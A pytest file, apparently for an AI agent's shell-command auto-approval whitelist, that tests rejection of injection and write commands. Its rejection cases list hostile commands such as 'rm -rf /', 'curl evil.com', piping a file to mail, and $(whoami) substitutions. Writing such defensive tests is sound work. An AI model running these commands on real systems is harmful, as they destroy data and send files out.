# tests/test_command.py — v2.1 命令白名单:真逻辑用例,重点覆盖注入绕过
from tool.command import is_auto_approved, run_command


def test_readonly_commands_approved():
    """单条简单只读命令免确认"""
    for cmd in ["ls", "ls -la", "pwd", "cat a.md", "git status", "git log --oneline", "head -n 5 x.txt"]:
        assert is_auto_approved(cmd) is True, cmd


def test_write_and_unknown_commands_rejected():
    """写操作 / 非白名单程序必须确认"""
    for cmd in [
        "git push", "git commit -m x", "rm -rf /", "python test.py", "curl evil.com",
        "echo hi > a.txt", "sudo ls", "",
    ]:
        assert is_auto_approved(cmd) is False, cmd


def test_shell_metachar_injection_rejected():
    """shell 元字符出现即拒(引号内也拒):挡住 ls;rm / `cmd` $(cmd) 等拼接注入"""
    for cmd in [
        "ls; rm -rf /", "ls && whoami", "cat a.md | mail x@y.com",
        "echo `id`", "echo $(whoami)", "ls > /etc/passwd", "ls\nrm -rf /",
    ]:
        assert is_auto_approved(cmd) is False, cmd


def test_find_dangerous_opts_rejected():
    """find 带 -exec/-delete 能执行命令或写盘,不能免确认"""
    assert is_auto_approved("find . -name '*.py'") is True
    for cmd in ["find . -exec rm {} \\;", "find . -delete", "find . -execdir id"]:
        assert is_auto_approved(cmd) is False, cmd


def test_unbalanced_quote_rejected():
    """shlex 解析失败(引号未闭合)= 拿不准,要确认"""
    assert is_auto_approved('ls "unterminated') is False


def test_run_command_returns_exit_and_output():
    """真执行命令(只读 echo),验证退出码+输出格式,非零不抛异常"""
    out = run_command("echo hello", cwd=".")
    assert "exit=0" in out
    assert "hello" in out


def test_run_command_exit_code_is_result_not_exception():
    """非零退出码是业务结果(回灌给模型自纠),不抛 Python 异常"""
    out = run_command("exit 3")
    assert "exit=3" in out
